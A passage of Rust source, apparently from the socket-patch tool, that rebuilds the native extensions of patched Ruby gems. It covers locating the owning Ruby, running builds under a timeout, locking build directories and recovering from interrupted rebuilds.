    /// the patch changes is not in that build, nothing is left to do and
    /// the copy counts as patched. The caller reports it as skipped.
    NotInBuild(String),
    /// The patch is incomplete on this copy ([`NOT_REBUILT_REASON`]): the
    /// record's files that the copy takes are written (there may be none),
    /// and the compiled code it runs is not the patch's, with nothing here
    /// to make it so. `result` says what was written, and none of it is
    /// undone: the patch's Ruby half stays in effect, and a gem that
    /// compiles its patched source later on its own relies on it. The
    /// caller fails the run on it. The same text, after the purl, is the
    /// run's warning.
    Incomplete(String),
}

/// [`apply_gem_package_patch`]'s outcome: the copy's result, and a run
/// warning `(code, detail)` the caller surfaces next to it. A result that
/// succeeded with a [`NOT_REBUILT_REASON`] warning wrote the record's files
/// and built nothing: the copy's compiled code is not the patch's. Unless
/// the caller compiles it itself (`--no-gem-native-rebuild`), that patch
/// is incomplete, which `caveat` says in a typed way.
#[derive(Debug, Clone)]
pub struct GemApplied {
    pub result: ApplyResult,
    pub warning: Option<(String, String)>,
    /// Set when `result` succeeded and is not the whole story
    /// ([`GemCaveat`]).
    pub caveat: Option<GemCaveat>,
}

impl GemApplied {
    /// The outcome of a copy whose patch is incomplete because `detail`
    /// ([`GemCaveat::Incomplete`]): `result` stands as it is, and the run
    /// warning carries the same text.
    fn incomplete(result: ApplyResult, package_key: &str, detail: String) -> GemApplied {
        GemApplied {
            result,
            warning: Some((
                NOT_REBUILT_REASON.to_string(),
                format!("{package_key}: {detail}"),
            )),
            caveat: Some(GemCaveat::Incomplete(detail)),
        }
    }
}

/// Where the Ruby that builds a copy's extension is looked for and run.
#[derive(Debug, Clone)]
pub struct RubyEnv {
    /// The project dir the Ruby on `PATH` runs from (a version manager's
    /// `.ruby-version` there picks the project's Ruby).
    pub cwd: PathBuf,
    /// Rebuild native extensions. `false` (`--no-gem-native-rebuild`): the
    /// caller compiles them itself, so patched sources are written without
    /// a build, as before #1996, with a [`NOT_REBUILT_REASON`] warning.
    pub rebuild: bool,
    /// `--offline`: a source gem that is not in the gem home's `cache/` is
    /// not downloaded, and neither is a gem its build needs.
    pub offline: bool,
    /// Where a line about a build goes while the run is still going: one
    /// when it starts and one when it ends ([`run_build`]). A build can
    /// take many minutes, and a run that prints nothing until its summary
    /// looks hung (#2144). `None`: nothing is said (`--json`, `--silent`).
    pub progress: Option<fn(&str)>,
}

impl RubyEnv {
    fn say(&self, line: &str) {
        if let Some(progress) = self.progress {
            progress(line);
        }
    }
}

/// `90` → `1m 30s`: how long a build took, for a person.
fn took(elapsed: Duration) -> String {
    let secs = elapsed.as_secs();
    match (secs / 60, secs % 60) {
        (0, s) => format!("{s}s"),
        (m, s) => format!("{m}m {s}s"),
    }
}

/// Run a build of `copy`'s extension (`run`, `from`: "its source gem with
/// the patch applied", "its upstream gem"), saying when it starts and how it
/// ended
/// ([`RubyEnv::progress`]). What the build was worth is the caller's to
/// say: one that exits cleanly may still have built nothing of the patch.
async fn run_build(
    probe: &Probe,
    run: RubyRun<'_>,
    copy: &GemCopy,
    env: &RubyEnv,
    from: &str,
) -> Result<String, String> {
    env.say(&format!(
        "Rebuilding the native extension of {} from {from}; this can take several minutes.",
        copy.full_name
    ));
    let started = std::time::Instant::now();
    let built = run_ruby(&probe.ruby, run, copy, env, BUILD_TIMEOUT).await;
    let ended = match &built {
        Ok(_) => "finished",
        Err(_) => "failed",
    };
    env.say(&format!(
        "The build of {} {ended} after {}.",
        copy.full_name,
        took(started.elapsed())
    ));
    built
}

/// The Ruby that builds a gem copy's extension, and where the build lands.
#[derive(Debug, Clone, PartialEq, Eq)]
struct Probe {
    ruby: PathBuf,
    gem_dir: PathBuf,
    /// Where `ruby` builds the gem's extension, as it spells the path: one
    /// of the copy's installed extension dirs.
    extension_dir: PathBuf,
    /// The gem's first require path as its gemspec spells it (`lib`).
    require_path: String,
    /// Every require path of the gem that stays inside it.
    require_paths: Vec<String>,
    /// `gem_dir` / `require_path`: where RubyGems copies the artifacts.
    lib_dir: PathBuf,
    /// What `ruby` said of itself, when it did.
    facts: Option<RubyFacts>,
}

/// What a Ruby says of itself in a [`RubyRun::ExtensionsDir`] run.
#[derive(Debug, Clone, PartialEq, Eq)]
struct RubyFacts {
    /// `RUBY_VERSION` (`3.4.10`).
    ruby_version: String,
    /// `Gem::VERSION`.
    rubygems_version: String,
    /// The suffix of the extensions it loads (`so`, `bundle`).
    dlext: String,
    /// `Gem::Platform.local` (`arm64-darwin-25`).
    platform: String,
    /// Whether a gem of the platform the run named runs on it; `None` when
    /// the run named none.
    runs_platform: Option<bool>,
}

impl RubyFacts {
    /// `RUBY_VERSION[/\d+\.\d+/]`: the dir a precompiled gem keeps the
    /// binary for this Ruby in (`3.4`).
    fn minor(&self) -> Option<String> {
        ruby_minor(&self.ruby_version)
    }

    fn versions(&self) -> RubyVersions {
        RubyVersions {
            ruby: Some(self.ruby_version.clone()),
            rubygems: Some(self.rubygems_version.clone()),
        }
    }
}

/// The `sp_extensions_dir` line of a [`RubyRun::ExtensionsDir`] run.
fn parse_extensions_dir(stdout: &str) -> Option<PathBuf> {
    stdout.lines().find_map(|line| {
        let (key, value) = line.split_once('\t')?;
        (key == "sp_extensions_dir" && !value.is_empty()).then(|| PathBuf::from(value))
    })
}

/// The `sp_ruby` line of a [`RubyRun::ExtensionsDir`] run.
fn parse_ruby_facts(stdout: &str) -> Option<RubyFacts> {
    stdout.lines().find_map(|line| {
        let mut fields = line.split('\t');
        (fields.next()? == "sp_ruby").then_some(())?;
        let (ruby_version, rubygems_version) = (fields.next()?, fields.next()?);
        let (dlext, platform) = (fields.next()?, fields.next()?);
        let runs_platform = match fields.next() {
            Some("yes") => Some(true),
            Some("no") => Some(false),
            _ => None,
        };
        (!ruby_version.is_empty() && !dlext.is_empty()).then(|| RubyFacts {
            ruby_version: ruby_version.to_string(),
            rubygems_version: rubygems_version.to_string(),
            dlext: dlext.to_string(),
            platform: platform.to_string(),
            runs_platform,
        })
    })
}

/// The Rubies that may own `copy`, best first: the one installed beside a
/// `<prefix>/lib/ruby/gems/<abi>` home (rbenv, asdf, rvm, a system Ruby),
/// then the `ruby` on `PATH`. A prefix inside the project (`project`) is
/// never one: the scanned repository does not choose the program run.
fn ruby_candidates(copy: &GemCopy, project: &Path) -> Vec<PathBuf> {
    let mut out = Vec::new();
    let exe = if cfg!(windows) { "ruby.exe" } else { "ruby" };
    let mut parts = copy.home.ancestors();
    parts.next(); // <abi>
    if let (Some(gems), Some(ruby), Some(lib), Some(prefix)) =
        (parts.next(), parts.next(), parts.next(), parts.next())
    {
        if gems.file_name().is_some_and(|n| n == "gems")
            && ruby.file_name().is_some_and(|n| n == "ruby")
            && lib.file_name().is_some_and(|n| n == "lib")
        {
            let candidate = prefix.join("bin").join(exe);
            let in_project = match (canonical(prefix), canonical(project)) {
                (Some(prefix), Some(project)) => prefix.starts_with(project),
                _ => prefix.starts_with(project),
            };
            if !in_project && candidate.is_file() {
                out.push(candidate);
            }
        }
    }
    if let Some(on_path) = crate::utils::process::resolve_tool("ruby") {
        if !out.contains(&on_path) {
            out.push(on_path);
        }
    }
    out
}

/// The `GEM_PATH` a build runs with: `homes` first (the copy's own, so an
/// `extconf.rb` requiring `mini_portile2` or `rb_sys` finds the copy
/// installed beside it; before it, a stage home holding the gems the build
/// needs and the install lacks), then the caller's, then RubyGems'
/// defaults (the trailing separator).
fn gem_path_for(homes: &[&Path]) -> Option<OsString> {
    let mut paths: Vec<PathBuf> = homes.iter().map(|home| home.to_path_buf()).collect();
    if let Some(existing) = std::env::var_os("GEM_PATH") {
        paths.extend(std::env::split_paths(&existing).filter(|p| !p.as_os_str().is_empty()));
    }
    let mut joined = std::env::join_paths(paths).ok()?;
    joined.push(if cfg!(windows) { ";" } else { ":" });
    Some(joined)
}

/// What a run of [`RUBY_SCRIPT`] is for.
enum RubyRun<'a> {
    /// Ask where this Ruby builds extensions for the copy's gem home, and
    /// what it is. Loads RubyGems and nothing of the gem. With `platform`
    /// it also says whether a gem of that platform runs on it.
    ExtensionsDir { platform: Option<&'a str> },
    /// Build the copy's extensions into `probe.extension_dir`: loads the
    /// installed gemspec and runs the gem's build scripts.
    Build(&'a Probe),
    /// Install the `.gem` at `archive` into the empty `stage_home`, building
    /// its extensions there: runs the archive's own build scripts.
    Install {
        archive: &'a Path,
        stage_home: &'a Path,
    },
    /// Extract the `.gem` at `archive`, which must be the gem `full_name`
    /// and declare extensions, into `stage_home`. Runs nothing of it.
    Unpack {
        archive: &'a Path,
        stage_home: &'a Path,
        full_name: &'a str,
    },
    /// Name the gems the staged gem at `spec` depends on that neither the
    /// stage home nor the copy's home (nor the caller's `GEM_PATH`) holds.
    MissingDeps {
        spec: &'a Path,
        stage_home: &'a Path,
    },
    /// Build the extensions of the staged gem at `spec` inside
    /// `stage_home`: runs the staged tree's build scripts.
    ///
    /// `recorded_args`: the installed copy is one RubyGems built, and the
    /// rebuild is given the arguments RubyGems recorded for it, as `gem
    /// pristine` gives them. A precompiled copy was built by its publisher,
    /// not here: arguments recorded for it were never used to build it
    /// (Bundler's `build.<gem>` setting is recorded for a platform gem
    /// too), so its rebuild takes none. Given them, a setting a project
    /// kept from the years a gem had no precompiled build
    /// (`build.nokogiri --use-system-libraries`) made the rebuild replace
    /// the library the gem ships with whichever the system has.
    StageBuild {
        spec: &'a Path,
        stage_home: &'a Path,
        recorded_args: bool,
    },
}

/// Run the Ruby program for `run` on `copy`, bounded by `budget` through
/// [`build_output_within`](crate::utils::process::build_output_within)
/// (a timeout kills the build's whole process group). `Ok` carries stdout;
/// `Err` a short reason (stderr's tail on a failed exit).
async fn run_ruby(
    ruby: &Path,
    run: RubyRun<'_>,
    copy: &GemCopy,
    env: &RubyEnv,
    budget: Duration,
) -> Result<String, String> {
    use crate::utils::process::{build_output_within, command_for, BoundedError};
    let mut command = command_for(ruby);
    command.arg("-e").arg(RUBY_SCRIPT).current_dir(&env.cwd);
    let mode = match run {
        RubyRun::ExtensionsDir { platform } => {
            command.arg("extensions_dir").arg(&copy.home);
            if let Some(platform) = platform {
                command.arg(platform);
            }
            "extensions_dir"
        }
        RubyRun::Build(probe) => {
            command
                .arg("build")
                .arg(&copy.spec_path)
                .arg(&probe.extension_dir)
                .arg(&probe.require_path);
            if let Some(gem_path) = gem_path_for(&[&copy.home]) {
                command.env("GEM_PATH", gem_path);
            }
            "build"
        }
        RubyRun::Install {
            archive,
            stage_home,
        } => {
            command
                .arg("install")
                .arg(archive)
                .arg(stage_home)
                .arg(&copy.home);
            // The installed copy's home, where the gems its build scripts
            // require were installed beside it.
            if let Some(gem_path) = gem_path_for(&[&copy.home]) {
                command.env("GEM_PATH", gem_path);
            }
            "install"
        }
        RubyRun::Unpack {
            archive,
            stage_home,
            full_name,
        } => {
            command
                .arg("unpack")
                .arg(archive)
                .arg(stage_home)
                .arg(full_name);
            "unpack"
        }
        RubyRun::MissingDeps { spec, stage_home } => {
            command.arg("missing_deps").arg(spec);
            if let Some(gem_path) = gem_path_for(&[stage_home, &copy.home]) {
                command.env("GEM_PATH", gem_path);
            }
            "missing_deps"
        }
        RubyRun::StageBuild {
            spec,
            stage_home,
            recorded_args,
        } => {
            command
                .arg("stage_build")
                .arg(spec)
                .arg(stage_home)
                .arg(&copy.home);
            if recorded_args {
                command.arg(&copy.full_name);
            }
            // The stage home first: the gems the build needs and the
            // install lacks were put there, and nowhere else.
            if let Some(gem_path) = gem_path_for(&[stage_home, &copy.home]) {
                command.env("GEM_PATH", gem_path);
            }
            "stage_build"
        }
    };
    // A Bundler-run parent (`bundle exec`, the Bundler plugin) must not
    // load the project's bundle into this Ruby.
    for (key, _) in std::env::vars_os() {
        let key_str = key.to_string_lossy();
        if key_str == "RUBYOPT" || key_str == "RUBYLIB" || key_str.starts_with("BUNDLE") {
            command.env_remove(&key);
        }
    }
    let output = crate::utils::fs::run_blocking(move || build_output_within(command, budget)).await;
    let output = match output {
        Err(BoundedError::TimedOut) => {
            return Err(format!(
                "{} {mode} did not finish within {} minutes",
                ruby.display(),
                budget.as_secs() / 60
            ))
        }
        Err(BoundedError::Spawn(e)) => {
            return Err(format!("could not run {}: {e}", ruby.display()))
        }
        Ok(output) => output,
    };
    if output.status.success() {
        Ok(String::from_utf8_lossy(&output.stdout).into_owned())
    } else {
        Err(stderr_tail(&String::from_utf8_lossy(&output.stderr)))
    }
}

/// How many lines of a failed build's output its error carries.
const DIAGNOSTIC_LINES: usize = 30;

/// The line mkmf prints above every configuration option the failed
/// `extconf.rb` accepts, one tab-indented line each.
const MKMF_OPTIONS_HEADING: &str = "Provided configuration options:";

/// How RubyGems starts its pointer to the `mkmf.log` of a failed
/// `extconf.rb`; the log's path is the next line that is not blank.
const MKMF_LOG_POINTER: &str = "To see why this extension failed to compile, please check the";

/// The useful end of a failed build's stderr, at most [`DIAGNOSTIC_LINES`]
/// lines of it. Dropped first, as they say nothing about the failure and
/// are what RubyGems ends the output of a failed `extconf.rb` with:
///
/// * its trailing "Gem files will remain installed" boilerplate;
/// * mkmf's list of configuration options, which is longer than the tail
///   for most gems, so the lines that name the cause, printed before it,
///   would be cut off;
/// * its pointer to the build's `mkmf.log`. Every build this module runs
///   is undone when it fails (the stage is removed, an in-place build's
///   extension dir is replaced with the one it had), and the log with it.
fn stderr_tail(stderr: &str) -> String {
    let text = stderr
        .split("\nGem files will remain installed")
        .next()
        .unwrap_or(stderr);
    let mut lines: Vec<&str> = Vec::new();
    let (mut in_options, mut log_path_next) = (false, false);
    for line in text.lines().map(str::trim_end) {
        if line.is_empty() {
            continue;
        }
        if std::mem::take(&mut in_options) && line.starts_with('\t') {
            in_options = true;
            continue;
        }
        if std::mem::take(&mut log_path_next) && line.ends_with("mkmf.log") {
            continue;
        }
        if line == MKMF_OPTIONS_HEADING {
            in_options = true;
        } else if line.starts_with(MKMF_LOG_POINTER) {
            log_path_next = true;
        } else {
            lines.push(line);
        }
    }
    let start = lines.len().saturating_sub(DIAGNOSTIC_LINES);
    let tail = lines[start..].join("\n");
    if tail.is_empty() {
        "the build exited with an error and no output".to_string()
    } else {
        tail
    }
}

/// `<home>/extensions/<platform>/<abi>/<full_name>` for every platform and
/// ABI dir of the home, whether or not the gem has a build there.
fn extension_dir_slots(copy: &GemCopy) -> Vec<PathBuf> {
    let mut out = Vec::new();
    let Ok(platforms) = std::fs::read_dir(copy.home.join("extensions")) else {
        return out;
    };
    for platform in platforms.flatten() {
        let Ok(abis) = std::fs::read_dir(platform.path()) else {
            continue;
        };
        for abi in abis.flatten() {
            out.push(abi.path().join(&copy.full_name));
        }
    }
    out.sort();
    out
}

/// A directory, not a symlink to one.
fn is_real_dir(path: &Path) -> bool {
    std::fs::symlink_metadata(path).is_ok_and(|m| m.is_dir())
}

/// The extension dirs of `full_name` under `home/extensions/*/*/`: a build
/// that is there, or one an unfinished rebuild left parked beside its
/// place ([`parked_build_path`]). A real run moves that one back before it
/// gets here ([`recover_interrupted_rebuild`]); a dry run only reads.
fn installed_extension_dirs(copy: &GemCopy) -> Vec<PathBuf> {
    extension_dir_slots(copy)
        .into_iter()
        .filter(|dir| is_real_dir(dir) || is_real_dir(&parked_build_path(dir)))
        .collect()
}

/// Where a rebuild parks the previous build of the extension dir `ext`:
/// beside it, so moving it there and back is a rename.
fn parked_build_path(ext: &Path) -> PathBuf {
    let leaf = ext
        .file_name()
        .map(|n| n.to_string_lossy().into_owned())
        .unwrap_or_default();
    ext.with_file_name(format!(".{leaf}.socket-patch-old"))
}

/// Where an in-place rebuild keeps the gem's own tree as it was before the
/// build ([`TreeSnapshot`]): beside the parked build of the extension dir
/// `ext`, outside the gem dir, where the gem's build scripts do not look
/// for sources.
fn tree_snapshot_path(ext: &Path) -> PathBuf {
    let leaf = ext
        .file_name()
        .map(|n| n.to_string_lossy().into_owned())
        .unwrap_or_default();
    ext.with_file_name(format!(".{leaf}.socket-patch-tree"))
}

/// Where the snapshot at `snapshot` ([`tree_snapshot_path`]) is staged
/// while it is taken.
fn tree_snapshot_stage(snapshot: &Path) -> PathBuf {
    let mut name = snapshot.as_os_str().to_os_string();
    name.push(".tmp");
    PathBuf::from(name)
}

/// Take the rebuild lock of a build dir (an extension dir about to be
/// parked, or a parked one): an exclusive advisory lock on the directory
/// itself. It follows the directory through its renames and goes when the
/// holder's process ends, however that happens, so a parked build that can
/// be locked belongs to no rebuild that is still running. The apply lock
/// does not say that: it is per project, and a gem home can be shared.
///
/// `Ok(None)` where a directory cannot be locked (Windows, a filesystem
/// without advisory locks): the caller goes ahead unguarded. `Err` of kind
/// `WouldBlock`: another process is rebuilding this gem right now. `Err`
/// of kind `NotFound`: `dir` is gone, or is no longer the directory that
/// was locked (its rebuild finished in between).
fn lock_build_dir(dir: &Path) -> std::io::Result<Option<std::fs::File>> {
    #[cfg(unix)]
    {
        use std::os::unix::fs::MetadataExt;
        let handle = std::fs::File::open(dir)?;
        // A lock this process dropped a moment ago can linger for the time
        // a child being spawned on another thread takes to exec: it holds
        // a copy of the descriptor until then. A live rebuild holds on.
        let mut attempts = 0;
        loop {
            match handle.try_lock() {
                Ok(()) => break,
                Err(std::fs::TryLockError::WouldBlock) if attempts < 5 => {
                    attempts += 1;
                    std::thread::sleep(Duration::from_millis(20));
                }
                Err(std::fs::TryLockError::WouldBlock) => {
                    return Err(std::io::Error::new(
                        std::io::ErrorKind::WouldBlock,
                        "another socket-patch run is rebuilding this gem's extension",
                    ));
                }
                Err(std::fs::TryLockError::Error(_)) => return Ok(None),
            }
        }
        let (locked, named) = (handle.metadata()?, std::fs::symlink_metadata(dir)?);
        if (locked.dev(), locked.ino()) != (named.dev(), named.ino()) {
            return Err(std::io::ErrorKind::NotFound.into());
        }
        Ok(Some(handle))
    }
    #[cfg(not(unix))]
    {
        let _ = dir;
        Ok(None)
    }
}

/// Put `copy` back together after a rebuild of it that never finished: its
/// process was interrupted, or killed, between parking the previous build
/// and recording the new one. `Ok(true)` when something was put right.
///
/// The sign is a parked build ([`parked_build_path`]) that no live process
/// holds. When the extension dir beside it is a finished build
/// (`gem.build_complete`: the interrupted build got that far, or `gem
/// pristine` ran since), that build stands and the parked one goes.
/// Otherwise whatever the build left is dropped, the parked build is moved
/// back, and the `lib/` copies of its artifacts are brought back in line
/// with it ([`realign_lib_copies`]). The build marker never left the gem
/// dir during the build, so it describes the build that is back.
///
/// The sources stay as the unfinished run left them, patched: with the
/// previous build back that is the state of a copy whose sources were
/// patched without a rebuild, which `apply` completes and `rollback`
/// undoes.
fn recover_interrupted_rebuild_sync(
    copy: &GemCopy,
    require_path: Option<&str>,
) -> std::io::Result<bool> {
    // The stage of a rebuild from the source gem that never finished is
    // dropped too: nothing of the copy is in it. One a live run holds is
    // that run's (`WouldBlock`).
    sweep_stale_stage(copy)?;
    let mut recovered = false;
    for ext in extension_dir_slots(copy) {
        let parked = parked_build_path(&ext);
        if !is_real_dir(&parked) {
            continue;
        }
        let _lock = match lock_build_dir(&parked) {
            Ok(lock) => lock,
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => continue,
            Err(e) => return Err(e),
        };
        refuse_link(&ext, "an extension dir")?;
        // An in-place build was under way: the gem's own tree goes back to
        // what it was before it ([`TreeSnapshot`]), whichever way the
        // extension dir is settled, since no marker speaks for what the
        // build left there. Unless one does: a run that died after it
        // recorded the build, before it dropped the parked one, left a
        // finished build that stands with its tree.
        //
        // Whether there is a snapshot is not guessed: one that cannot be
        // probed may be all that says the tree holds a half-made build, and
        // settling the extension dir without it would leave that build in
        // the tree with nothing to undo it from.
        let snapshot = tree_snapshot_path(&ext);
        let taken = try_entry_type(&snapshot)?.is_some_and(|kind| kind.is_dir());
        let in_place = taken && !build_committed_since(copy, &ext, &snapshot)?;
        if in_place {
            restore_tree(copy, &snapshot)?;
        }
        if ext.join(BUILD_COMPLETE).is_file() {
            remove_dir_if_exists(&parked)?;
            if let Some(require_path) = require_path.filter(|_| in_place) {
                realign_lib_copies(copy, &ext, require_path);
            }
        } else {
            remove_dir_if_exists(&ext)?;
            std::fs::rename(&parked, &ext)?;
            if let Some(require_path) = require_path {
                realign_lib_copies(copy, &ext, require_path);
            }
        }
        recovered = true;
    }
    // No rebuild is under way now, so a snapshot that is left is nobody's.
    drop_stale_tree_snapshots(copy);
    Ok(recovered)
}

/// Bring the `lib/` copies of `ext`'s artifacts back in line with it:
/// RubyGems installs them as copies of the extension dir's files, and a
/// build stopped late has already replaced some. Only a copy that is there
/// is rewritten. Best effort, as RubyGems loads the extension dir first.
fn realign_lib_copies(copy: &GemCopy, ext: &Path, require_path: &str) {
    for rel in artifact_rels(ext) {
        let (built, lib) = (ext.join(&rel), copy.gem_dir.join(require_path).join(&rel));
        let (Ok(bytes), Ok(current)) = (
            read_regular_to_bytes_sync(&built),
            read_regular_to_bytes_sync(&lib),
        ) else {
            continue;
        };
        if bytes == current {
            continue;
        }
        let perms = std::fs::metadata(&built).map(|m| m.permissions());
        let _ = replace_file(&lib, |stage| {
            std::fs::write(stage, &bytes)?;
            match &perms {
                Ok(perms) => std::fs::set_permissions(stage, perms.clone()),
                Err(_) => Ok(()),
            }
        });
    }
}

/// [`recover_interrupted_rebuild_sync`] for `copy`, with the require path
/// its gemspec's text names.
async fn recover_interrupted_rebuild(copy: &GemCopy) -> std::io::Result<bool> {
    let require_path = require_path_of(copy).await;
    let copy = copy.clone();
    crate::utils::fs::run_blocking(move || {
        recover_interrupted_rebuild_sync(&copy, require_path.as_deref())
    })
    .await
}

/// Why an unfinished rebuild of `copy` could not be put right, as the
/// reason of a refusal.
fn recovery_refusal(copy: &GemCopy, error: &std::io::Error) -> String {
    let unlockable = error
        .get_ref()
        .is_some_and(|inner| inner.to_string() == UNLOCKED_STAGE_IN_USE);
    if unlockable {
        format!(
            "a rebuild of this gem's extension is running right now, or one was interrupted \
             less than {} minutes ago (a directory cannot be locked here, so the two cannot \
             be told apart); run again when it has finished, or after that time",
            UNLOCKED_STAGE_AGE.as_secs() / 60
        )
    } else if error.kind() == std::io::ErrorKind::WouldBlock {
        "another socket-patch run is rebuilding this gem's extension right now; run again \
         when it has finished"
            .to_string()
    } else {
        format!(
            "a rebuild of this gem's extension that an earlier run did not finish could not \
             be undone ({error}); run `gem pristine {} --extensions`",
            gem_name_of(&copy.full_name)
        )
    }
}

/// The copy's require paths, from its gemspec's text, those that stay
/// inside the gem: `None` when the spec cannot be read or its first (where
/// RubyGems copies a built extension) is not one of them.
async fn require_paths_of(copy: &GemCopy) -> Option<Vec<String>> {
    let text = crate::utils::fs::read_regular_to_string(&copy.spec_path)
        .await
        .ok()?;
    let paths = parse_require_paths(&text)?;
    is_safe_relative_subpath(paths.first()?).then(|| {
        paths
            .into_iter()
            .filter(|path| is_safe_relative_subpath(path))
            .collect()
    })
}

/// The copy's first require path ([`require_paths_of`]).
async fn require_path_of(copy: &GemCopy) -> Option<String> {
    require_paths_of(copy).await?.into_iter().next()
}

fn same_path(a: &Path, b: &Path) -> bool {
    match (canonical(a), canonical(b)) {
        (Some(a), Some(b)) => a == b,
        _ => a == b,
    }
}

fn canonical(p: &Path) -> Option<PathBuf> {
    std::fs::canonicalize(p).ok()
}

/// What a rebuild of a copy needs that files alone tell: nothing is run to
/// learn it, so a dry run can refuse on it too.
#[derive(Debug, Clone)]
struct Preflight {
    /// What a Ruby is matched to. For a gem RubyGems built: the copy's
    /// extension dirs, `<home>/extensions/<platform>/<abi>/<full_name>`.
    /// For a precompiled copy, which has none: the home's
    /// `extensions/<platform>/<abi>` dirs, where the Ruby that owns the
    /// home built its other gems.
    installed: Vec<PathBuf>,
    /// The Rubies that may own the install, best first.
    candidates: Vec<PathBuf>,
    /// The gem's require paths, from its gemspec's text; RubyGems copies a
    /// built extension under the first.
    require_paths: Vec<String>,
}

/// The home's `extensions/<platform>/<abi>` dirs.
fn abi_dirs(copy: &GemCopy) -> Vec<PathBuf> {
    let mut dirs: Vec<PathBuf> = extension_dir_slots(copy)
        .iter()
        .filter_map(|slot| slot.parent().map(Path::to_path_buf))
        .filter(|abi| is_real_dir(abi))
        .collect();
    dirs.dedup();
    dirs
}

/// The [`Preflight`] of `copy`. A gem RubyGems built with no extension dir
/// (installed by a RubyGems older than 2.2, or its build removed) has no
/// build a Ruby can be matched to; a `precompiled` copy never has one.
/// `Err` names why the copy cannot be rebuilt.
async fn rebuild_preflight(
    copy: &GemCopy,
    env: &RubyEnv,
    precompiled: bool,
) -> Result<Preflight, String> {
    let installed = {
        let copy = copy.clone();
        crate::utils::fs::run_blocking(move || {
            if precompiled {
                abi_dirs(&copy)
            } else {
                installed_extension_dirs(&copy)
            }
        })
        .await
    };
    if !precompiled && installed.is_empty() {
        return Err(format!(
            "the gem has no compiled extension dir under {} (it was installed by a \
             RubyGems older than 2.2, or its build is missing)",
            copy.home.join("extensions").display()
        ));
    }
    let require_paths = require_paths_of(copy).await.ok_or_else(|| {
        format!(
            "{} does not name a require path inside the gem",
            copy.spec_path.display()
        )
    })?;
    let candidates = ruby_candidates(copy, &env.cwd);
    if candidates.is_empty() {
        return Err("no `ruby` was found on PATH to rebuild it with".to_string());
    }
    Ok(Preflight {
        installed,
        candidates,
        require_paths,
    })
}

/// Whether a gem home's leaf dir names a Ruby ABI (`3.4.0`), as the homes
/// RubyGems and Bundler lay out do (`<prefix>/lib/ruby/gems/3.4.0`,
/// `vendor/bundle/ruby/3.4.0`, `~/.gem/ruby/3.4.0`).
fn abi_of_home(home: &Path) -> Option<String> {
    let leaf = home.file_name()?.to_str()?;
    let versioned = leaf.starts_with(|c: char| c.is_ascii_digit())
        && leaf.contains('.')
        && leaf.bytes().all(|b| b.is_ascii_digit() || b == b'.');
    versioned.then(|| leaf.to_string())
}

/// `major.minor` of a Ruby version or ABI (`3.4.10`, `3.4.0`,
/// `3.4.0-static`): what a precompiled gem names the dir of the binary it
/// ships for that Ruby.
fn ruby_minor(version: &str) -> Option<String> {
    let mut parts = version.split(['.', '-', '+']);
    let (major, minor) = (parts.next()?, parts.next()?);
    let numeric = |part: &str| !part.is_empty() && part.bytes().all(|b| b.is_ascii_digit());
    (numeric(major) && numeric(minor)).then(|| format!("{major}.{minor}"))
}

/// The Ruby `major.minor` a gem home is laid out for, when its files tie it
/// to exactly one: the ABI its dir name carries (`…/ruby/3.4.0`) and the
/// ABI of every `extensions/<platform>/<abi>` dir in it agree. `None` for a
/// home that shows no ABI (a custom `GEM_HOME` holding no compiled gem) or
/// more than one: any Ruby may be pointed at such a home. It decides one
/// thing: whether a grafted copy needs a Ruby asked which one is running
/// `apply` ([`built_state`]). It is no condition of attestation.
fn home_minor(copy: &GemCopy) -> Option<String> {
    let mut minors: Vec<String> = abi_dirs(copy)
        .iter()
        .filter_map(|dir| dir.file_name()?.to_str().and_then(ruby_minor))
        .collect();
    minors.extend(abi_of_home(&copy.home).as_deref().and_then(ruby_minor));
    minors.sort();
    minors.dedup();
    match minors.as_slice() {
        [one] => Some(one.clone()),
        _ => None,
    }
}

/// How a candidate Ruby that answered, and builds this gem's extension
/// somewhere else than where the installed one is, ends its line in
/// [`find_ruby`]'s error. The copy is then in a gem home that Ruby does
/// not install into, so a `bundle install` run with it does not replace
/// the copy either: a remedy checks for this.
pub const OWNED_BY_ANOTHER_RUBY: &str = "(another Ruby's)";

/// Find the Ruby that owns `copy`'s install. Each candidate is asked where
/// it builds extensions for the gem home, and what it is
/// ([`RubyRun::ExtensionsDir`]), which loads nothing of the gem. `Err`
/// names why none qualifies.
///
/// For a gem RubyGems built (`platform: None`) the owner is the Ruby whose
/// extension dir for this gem is the installed
/// `<home>/extensions/<platform>/<abi>/` one (its platform and ABI).
///
/// A precompiled copy (of `platform`) has no extension dir to match. Its
/// owner:
///
/// * runs gems of that platform (`Gem::Platform#===`, as RubyGems picks a
///   platform gem), and
/// * builds extensions for the ABI this gem home has some for (the
///   `<abi>` of its `extensions/<platform>/<abi>` dirs, from its other
///   native gems; the platform dir above it may be spelled for another OS
///   release); in a home with none, its ABI is the one the home's dir name
///   carries (`…/ruby/3.4.0`), when it carries one. A home that shows
///   neither is taken to be the candidate's.
///
/// Its facts are then part of the answer: the build is grafted over the
/// binary the gem keeps for that Ruby's `major.minor`.
async fn find_ruby(
    copy: &GemCopy,
    env: &RubyEnv,
    preflight: Preflight,
    platform: Option<&str>,
) -> Result<Probe, String> {
    let Preflight {
        installed,
        candidates,
        require_paths,
    } = preflight;
    let require_path = require_paths.first().cloned().unwrap_or_default();
    let mut reasons = Vec::new();
    for ruby in candidates {
        let run = RubyRun::ExtensionsDir { platform };
        let stdout = match run_ruby(&ruby, run, copy, env, PROBE_TIMEOUT).await {
            Ok(s) => s,
            Err(e) => {
                reasons.push(format!("{}: {e}", ruby.display()));
                continue;
            }
        };
        let facts = parse_ruby_facts(&stdout);
        let Some(extensions_dir) = parse_extensions_dir(&stdout) else {
            reasons.push(format!("{}: unreadable probe output", ruby.display()));
            continue;
        };
        let extension_dir = extensions_dir.join(&copy.full_name);
        let disowned = match platform {
            None if installed.iter().any(|d| same_path(d, &extension_dir)) => None,
            None => Some(format!(
                "{} builds into {}, but the installed extension is {} {OWNED_BY_ANOTHER_RUBY}",
                ruby.display(),
                extension_dir.display(),
                installed
                    .iter()
                    .map(|d| d.display().to_string())
                    .collect::<Vec<_>>()
                    .join(", ")
            )),
            Some(platform) => match &facts {
                None => Some(format!("{}: unreadable probe output", ruby.display())),
                Some(facts) if facts.runs_platform != Some(true) => Some(format!(
                    "{} is a {} Ruby, which does not run {platform} gems",
                    ruby.display(),
                    facts.platform
                )),
                Some(_) => {
                    let abi_dir = extensions_dir.file_name().map(|n| n.to_os_string());
                    let abi = abi_dir
                        .as_ref()
                        .map(|n| n.to_string_lossy().trim_end_matches("-static").to_string())
                        .unwrap_or_default();
                    let owns = if installed.is_empty() {
